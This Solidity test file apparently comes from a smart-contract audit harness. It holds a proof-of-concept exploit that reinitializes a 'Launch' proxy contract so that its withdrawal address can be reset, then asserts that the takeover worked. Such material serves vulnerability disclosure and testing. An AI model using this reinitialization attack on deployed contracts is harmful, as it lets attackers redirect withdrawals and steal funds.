// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(address(this));

        bytes memory data = abi.encodeWithSelector(
            Launch.initialize.selector,
            admin.addr,
            testLaunchId,
            admin.addr,
            18
        );

        bool ok = _bypass("reinitialize proxy to reset withdrawal address", address(launch), data);
        assertTrue(ok, "reinitialization did not succeed");
        assertEq(launch.withdrawalAddress(), admin.addr, "withdrawal address not changed");
    }
}
